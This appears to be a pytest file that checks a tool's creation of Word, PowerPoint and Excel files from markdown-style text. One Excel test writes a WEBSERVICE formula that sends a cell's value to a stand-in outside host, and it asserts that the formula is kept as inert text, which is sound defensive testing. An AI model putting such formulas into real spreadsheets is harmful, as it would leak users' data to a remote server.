"""Real Word, PowerPoint and Excel files (office.py). Every file here is opened again with a library that reads the real format."""

import io

import openpyxl
import pytest
from docx import Document
from pptx import Presentation

from toby import buddy, office, tools

TEXT = """# What is MCP?
MCP is a **common way** for AI apps to use tools.

## Why
- Every app had its *own* way
- One plug fits all: `mcp`, also 2*3*4

## How
1. The app asks
2. The AI picks & runs

| Part | Job |
|---|---|
| Client | In the app |
"""


@pytest.fixture
def desktop(tmp_path, monkeypatch):
    folder = tmp_path / "Desktop"
    folder.mkdir()
    monkeypatch.setattr(tools, "known_folder", lambda name: folder)
    return folder


def slides(path):
    """[(title, [the lines])] of a real presentation."""
    return [(s.shapes.title.text, [p.text for h in s.placeholders if h.placeholder_format.idx for p in h.text_frame.paragraphs])
            for s in Presentation(str(path)).slides]


def test_a_word_file_has_a_title_headings_points_and_a_table(desktop):
    assert tools.desktop_doc("create", "MCP.docx", TEXT).startswith("created ")
    doc = Document(str(desktop / "MCP.docx"))
    said = [(p.style.name, p.text) for p in doc.paragraphs if p.text]
    assert said == [("Title", "What is MCP?"), ("Normal", "MCP is a common way for AI apps to use tools."), ("Heading 1", "Why"),
                    ("List Bullet", "Every app had its own way"), ("List Bullet", "One plug fits all: mcp, also 2*3*4"),
                    ("Heading 1", "How"), ("Normal", "1. The app asks"), ("Normal", "2. The AI picks & runs")]
    assert [r.text for r in doc.paragraphs[1].runs if r.bold] == ["common way"]
    assert [[c.text for c in row.cells] for row in doc.tables[0].rows] == [["Part", "Job"], ["Client", "In the app"]]
    assert doc.core_properties.author == ""


def test_slides_have_a_cover_and_one_for_each_heading(desktop):
    tools.desktop_doc("create", "talk.ppt", TEXT)
    assert slides(desktop / "talk.pptx") == [
        ("What is MCP?", ["MCP is a common way for AI apps to use tools."]),
        ("Why", ["Every app had its own way", "One plug fits all: mcp, also 2*3*4"]),
        ("How", ["1. The app asks", "2. The AI picks & runs", "Part – Job", "Client – In the app"])]
    assert Presentation(str(desktop / "talk.pptx")).slide_width > 12_000_000  # wide


@pytest.mark.parametrize("text, wanted", [
    ("Slide 1: Tea\n- green\n## Slide 2 - Milk\n- cold", [("my talk", []), ("Tea", ["green"]), ("Milk", ["cold"])]),
    ("Testing\n\nWhy\nIt finds bugs.\n\nKinds\nUnit", [("Testing", []), ("Why", ["It finds bugs."]), ("Kinds", ["Unit"])]),
    ("Only one line", [("my talk", []), ("my talk", ["Only one line"])]),
    ("## Many\n" + "\n".join(f"- point {i}" for i in range(12)),
     [("my talk", []), ("Many", [f"point {i}" for i in range(9)]), ("Many", ["point 9", "point 10", "point 11"])])])
def test_slides_from_a_text_that_looks_different(desktop, text, wanted):
    tools.desktop_doc("create", "my_talk.pptx", text)
    got = slides(desktop / "my_talk.pptx")
    assert got == wanted


def test_an_excel_file_has_numbers_and_only_harmless_formulas(desktop):
    tools.desktop_doc("create", "costs.xlsx", '| Item | Price |\n|---|---|\n| Tea | 1,200 |\n| Milk | 45.5 |\n| Phone | 0123 |\n'
                                              '| Total | =SUM(B2:B3) |\n| Bad | =WEBSERVICE("http://x/"&B2) |')
    sheet = openpyxl.load_workbook(desktop / "costs.xlsx").active
    assert [c.value for c in sheet["B"]] == ["Price", 1200, 45.5, "0123", "=SUM(B2:B3)", '=WEBSERVICE("http://x/"&B2)']
    assert [c.data_type for c in sheet["B"]][-2:] == ["f", "s"]  # the last one is only words
    assert sheet["A1"].font.bold and sheet.freeze_panes == "A2"
    tools.desktop_doc("create", "list.xlsx", 'Name, City\nSam, "Pune, India"')
    assert [[c.value for c in row] for row in openpyxl.load_workbook(desktop / "list.xlsx").active] == [["Name", "City"], ["Sam", "Pune, India"]]


@pytest.mark.parametrize("rows, last", [
    ("| Tea | 5 |\n| Milk | 6 |\n| Rice | 7 |\n| Total | =SUM(B2:B3) |", "=SUM(B2:B4)"),  # as the AI really miscounted, 2026-12-27
    ("| Tea | 5 |\n| Milk | 6 |\n| Mean | =average(b2:b9) |", "=average(B2:B3)"),
    ("| Tea | 5 |\n| Half | =SUM(B2:B2) |\n| Milk | 6 |\n| Rest | =SUM(B4:B4) |", "=SUM(B4:B4)"),  # totals in between: yours to say
    ("| Tea | 5 |\n| Total | =SUM(A2:A2) |", "=SUM(A2:A2)")])
def test_the_total_under_a_column_counts_every_row(desktop, rows, last):
    tools.desktop_doc("create", "t.xlsx", "| Item | Price |\n" + rows)
    sheet = openpyxl.load_workbook(desktop / "t.xlsx").active
    assert sheet.cell(sheet.max_row, 2).value == last and office.holds(desktop / "t.xlsx", "| Item | Price |\n" + rows)


@pytest.mark.parametrize("name, read", [("a.docx", lambda p: [x.text for x in Document(str(p)).paragraphs]),
                                        ("a.pptx", lambda p: [t for t, _ in slides(p)])])
def test_adding_keeps_what_was_there_and_undo_takes_it_out(desktop, monkeypatch, name, read):
    undo = []
    monkeypatch.setattr(buddy, "can_undo", undo.append)
    tools.desktop_doc("create", name, "# One\n## First\n- a")
    before = (desktop / name).read_bytes()
    tools.desktop_doc("append", name, "## Second\n- b")
    assert {"One", "First", "Second"} <= set(read(desktop / name))
    undo.pop()()
    assert (desktop / name).read_bytes() == before
    undo.pop()()
    assert not (desktop / name).exists()


def test_adding_to_your_own_word_file_without_our_styles(desktop):
    from docx.enum.style import WD_STYLE_TYPE

    doc = Document()
    for style in [s for s in doc.styles if s.type == WD_STYLE_TYPE.PARAGRAPH and s.name != "Normal"]:
        style.delete()
    doc.add_paragraph("mine")
    doc.save(str(desktop / "mine.docx"))
    tools.desktop_doc("append", "mine.docx", "## More\n- tea")
    assert [p.text for p in Document(str(desktop / "mine.docx")).paragraphs] == ["mine", "More", "• tea"]


def test_nothing_is_lost_or_half_written(desktop, monkeypatch):
    tools.desktop_doc("create", "a.xlsx", "x, y\n1, 2")
    tools.desktop_doc("create", "a.docx", "precious")
    before = {p.name: p.read_bytes() for p in desktop.iterdir()}
    for action, name, text, why in (("append", "a.xlsx", "3, 4", "charts"), ("create", "a.docx", "x", "already exists"),
                                    ("replace", "a.docx", " \n---\n", "nothing to put"), ("append", "b.pptx", "x", "there is no")):
        with pytest.raises(tools.ToolError, match=why):
            tools.desktop_doc(action, name, text)

    def locked(self, data):
        raise PermissionError

    monkeypatch.setattr(type(desktop), "write_bytes", locked)
    with pytest.raises(tools.ToolError, match="open in Word"):
        tools.desktop_doc("replace", "a.docx", "new")
    assert {p.name: p.read_bytes() for p in desktop.iterdir()} == before


def test_it_looks_again_at_the_real_file(tmp_path):
    for name in ("a.docx", "a.pptx", "a.xlsx"):
        path, text = tmp_path / name, "| a | b |\n| 1 | two |" if name == "a.xlsx" else TEXT
        path.write_bytes(office.make(path, text))
        assert office.holds(path, text) and not office.holds(path, text + "\n| never | there |")
    assert not office.holds(tmp_path / "gone.docx", "x")


def test_signs_no_office_file_may_have_are_left_out():
    path = tools.Path("a.docx")
    assert Document(io.BytesIO(office.make(path, "a\x0bb\x00c\ud800d"))).paragraphs[0].text in ("abcd", "a")
